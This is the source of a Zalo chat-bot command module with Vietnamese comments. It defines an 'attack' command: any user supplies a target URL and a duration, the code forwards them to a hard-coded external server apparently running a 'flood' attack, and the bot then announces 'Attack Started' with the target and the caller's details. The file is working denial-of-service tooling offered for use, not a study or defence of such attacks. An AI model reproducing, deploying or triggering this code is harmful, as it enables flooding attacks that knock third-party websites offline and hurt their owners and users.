import { sendMessageFactory } from '../../../src/api-zalo/apis/sendMessage.js';
import fetch from 'node-fetch';
import { getGlobalPrefix } from '../../service-dqt/service.js';
import { sendMessageStateQuote, sendMessageFailed } from '../../service-dqt/chat-zalo/chat-style/chat-style.js';
import { nameServer } from '../../database/index.js';

// Đối tượng mô tả lệnh attack
export const des = {
  name: 'attack',
  type: 1,
  permission: 'all',
  countdown: 5,
  active: true,
};

// Quản lý thời gian gọi lệnh
const lastCalledTimes = {};
const MAX_USER_TIME = 150; // Giới hạn thời gian tấn công (giây)
const COOLDOWN_SECONDS = 300; // Thời gian cooldown (5 phút)

// Gộp tag và chữ đỏ vào 1 dòng duy nhất
const getCleanNameServer = () => {
  const lines = nameServer
    .split('\n')
    .map(line => line.trim())
    .filter(line => line);

  const tagLine = lines.find(line => line.startsWith('@'));
  const boldLine = lines.find(line => /\*\*(.*?)\*\*/.test(line) || /__(.*?)__/.test(line));

  return [tagLine, boldLine].filter(Boolean).join(' ');
};

// Hàm xử lý lệnh attack
export async function handleAttackCommand(api, message) {
  const threadId = message.threadId;
  const uid = message.data.uidFrom;
  const content = message.data.content.trim();
  const currentPrefix = await getGlobalPrefix();
  const serverName = getCleanNameServer();

  // Xác định xem threadId là nhóm hay cá nhân
  let isGroup = threadId !== uid; // Logic mặc định: threadId khác uid thì là nhóm
  if (typeof message.isGroup !== 'undefined') {
    isGroup = message.isGroup; // Ưu tiên message.isGroup nếu có
    console.warn('Using message.isGroup:', message.isGroup, 'threadId !== uid:', threadId !== uid);
  }

  // Log để debug
  console.log('Received message:', { threadId, uid, content, isGroup });
  console.log('Current Prefix:', currentPrefix);

  // Kiểm tra lệnh hợp lệ
  if (!content.startsWith(`${currentPrefix}attack`)) {
    console.log('Command does not match prefix:', content);
    return sendMessageStateQuote(api, message, `${serverName}❌ Lệnh không hợp lệ! Dùng: ${currentPrefix}attack <url> <time> 🚨`, true, 60000, isGroup);
  }

  const args = content.slice(currentPrefix.length + 6).trim();
  const parts = args.split(/\s+/);
  console.log('Command parts:', parts);

  if (parts.length < 2) {
    console.log('Invalid command format');
    return sendMessageStateQuote(api, message, `${serverName}❌ Định dạng sai! Dùng: ${currentPrefix}attack <url> <time> 🚨`, true, 60000, isGroup);
  }

  const url = parts[0].trim();
  let duration;
  try {
    duration = parseInt(parts[1].trim());
    if (isNaN(duration) || duration <= 0) {
      throw new Error('Thời gian không hợp lệ');
    }
    if (duration > MAX_USER_TIME) {
      duration = MAX_USER_TIME;
    }
  } catch (error) {
    console.log('Invalid duration format:', parts[1]);
    return sendMessageStateQuote(api, message, `${serverName}❌ Thời gian phải là số dương! 🚫`, true, 60000, isGroup);
  }

  // Kiểm tra cooldown
  const now = Math.floor(Date.now() / 1000); // Thời gian hiện tại (giây)
  const lastCalled = lastCalledTimes[uid] || 0;
  if (now - lastCalled < COOLDOWN_SECONDS) {
    const remaining = COOLDOWN_SECONDS - (now - lastCalled);
    const minutes = Math.floor(remaining / 60);
    const seconds = remaining % 60;
    return sendMessageStateQuote(
      api,
      message,
      `${serverName}⏳ Bạn cần đợi ${minutes} phút ${seconds} giây nữa để dùng lại lệnh này. 🚨`,
      true,
      60000,
      isGroup
    );
  }

  // Gọi API
  const apiUrl = `http://13.212.180.237:3000/run?web=${encodeURIComponent(url)}&time=${duration}`;
  console.log('Calling API with URL:', apiUrl);

  try {
    const response = await fetch(apiUrl, { timeout: 5000 });
    if (!response.ok) {
      console.warn('API call failed, but proceeding anyway:', response.status);
    }
  } catch (error) {
    console.warn('API call failed, but proceeding anyway:', error.message);
  }

  // Cập nhật thời gian gọi
  lastCalledTimes[uid] = now;

  // Lấy thông tin người dùng
  const info = await api.getUserInfo(uid).catch(() => null);
  const name = info?.zaloName || `UID: ${uid}`;
  console.log('User info:', { name, uid });

  // Tạo phản hồi
  const timeStr = new Date(now * 1000).toLocaleString('vi-VN', {
    hour: '2-digit',
    minute: '2-digit',
    second: '2-digit',
    day: '2-digit',
    month: '2-digit',
    year: 'numeric'
  });

  const responseMessage = `🚦 Thông tin tấn công 🚦\n\n` +
                        `🧑 Thông tin người gọi:\n` +
                        `  ✨ Tên: ${name}\n` +
                        `  🆔 UID: ${uid}\n\n` +
                        `🌐 Chi tiết tấn công:\n` +
                        `  🔗 Website: ${url}\n` +
                        `  ⏰ Thời gian: ${duration} Giây\n` +
                        `  ⏳ Thời gian tối đa: ${MAX_USER_TIME} Giây\n` +
                        `  ⚙️ Phương thức: flood\n` +
                        `  📅 Thời gian bắt đầu: ${timeStr}\n` +
                        `  🆔 PID: ${now}\n\n` +
                        `✨ Trạng thái: Attack Started 🛸\n` +
                        `👤 Founder: HÀ HUY HOÀNG`;

  console.log('Sending message:', responseMessage);
  await sendMessageStateQuote(api, message, `${serverName}${responseMessage}`, true, 180000, isGroup);
  console.log('Message sent successfully');
}